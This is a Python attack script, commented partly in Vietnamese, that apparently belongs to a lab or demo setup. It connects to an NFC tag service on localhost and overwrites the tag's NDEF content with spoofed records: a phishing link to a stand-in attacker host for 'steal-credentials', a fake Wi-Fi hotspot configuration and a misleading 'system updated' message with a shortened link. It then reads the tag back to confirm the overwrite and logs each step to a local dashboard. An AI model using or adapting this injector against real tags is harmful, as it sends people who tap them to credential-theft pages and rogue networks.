#!/usr/bin/env python3
"""NFC NDEF Injector — ghi đè content thẻ NFC bằng payload giả mạo"""

import socket
import json
import time
import requests
import ndef
from colorama import Fore, init

init(autoreset=True)

NFC_HOST = '127.0.0.1'
NFC_PORT = 6011

DASHBOARD_URL = 'http://127.0.0.1:8080/api/log'


def send_dashboard_log(event_type, level, message, uid=None, extra=None):
    try:
        payload = {
            'type': event_type,
            'level': level,
            'message': message,
            'uid': uid,
            'extra': extra or {},
            'timestamp': time.time()
        }
        requests.post(DASHBOARD_URL, json=payload, timeout=1)
    except Exception:
        pass


PAYLOADS = {
    'phishing_url': ('URI', 'https://evil.attacker.com/steal-credentials'),
    'fake_wifi': (
        'MIME',
        'application/vnd.wfa.wsc',
        b'\x10\x26\x00\x01\x01'
        b'\x10\x45\x00\x0cFakeHotspot'
        b'\x10\x27\x00\x08password'
    ),
    'malicious_text': ('TEXT', 'Hệ thống đã cập nhật. Truy cập: bit.ly/fake'),
}


def make_payload(ptype: str) -> bytes:
    if ptype == 'phishing_url':
        r = ndef.UriRecord(PAYLOADS['phishing_url'][1])
    elif ptype == 'malicious_text':
        r = ndef.TextRecord(PAYLOADS['malicious_text'][1])
    else:
        r = ndef.UriRecord('https://evil.example.com')

    return b''.join(ndef.message_encoder([r]))


def inject(ptype: str):
    ndef_bytes = make_payload(ptype)

    send_dashboard_log(
        event_type='ndef_injection',
        level='warning',
        message=f'NDEF INJECTION attempt: payload={ptype}',
        extra={
            'payload_type': ptype,
            'target_host': NFC_HOST,
            'target_port': NFC_PORT,
            'ndef_hex_length': len(ndef_bytes.hex())
        }
    )

    s = socket.socket()
    s.settimeout(3)
    s.connect((NFC_HOST, NFC_PORT))

    payload = {
        'cmd': 'WRITE_NDEF',
        'ndef_hex': ndef_bytes.hex()
    }

    s.send(json.dumps(payload).encode())
    resp = json.loads(s.recv(512).decode())
    s.close()

    send_dashboard_log(
        event_type='ndef_injection',
        level='warning',
        message=f'NDEF INJECTION result for payload={ptype}: {resp}',
        extra={
            'payload_type': ptype,
            'response': resp
        }
    )

    return resp


print(f'{Fore.RED}=== NFC NDEF Injection Attack ===\n')

send_dashboard_log(
    event_type='ndef_injection',
    level='warning',
    message='NFC NDEF Injection Attack started',
    extra={
        'target_host': NFC_HOST,
        'target_port': NFC_PORT
    }
)

for ptype in ['phishing_url', 'malicious_text']:
    print(f'{Fore.RED}[INJECT] Overwriting with: {ptype}')

    r = inject(ptype)

    print(f'{Fore.RED}[INJECT] Result: {r}')

    # Xác minh: đọc lại tag
    s = socket.socket()
    s.settimeout(2)
    s.connect((NFC_HOST, NFC_PORT))
    s.send(json.dumps({'cmd': 'READ_NDEF'}).encode())
    verify = json.loads(s.recv(2048).decode())
    s.close()

    print(f'{Fore.RED}[VERIFY] New NDEF: {verify["records"]}\n')

    send_dashboard_log(
        event_type='ndef_injection',
        level='warning',
        message=f'NDEF INJECTION verified. New NDEF={verify["records"]}',
        extra={
            'payload_type': ptype,
            'verified_records': verify.get('records', [])
        }
    )
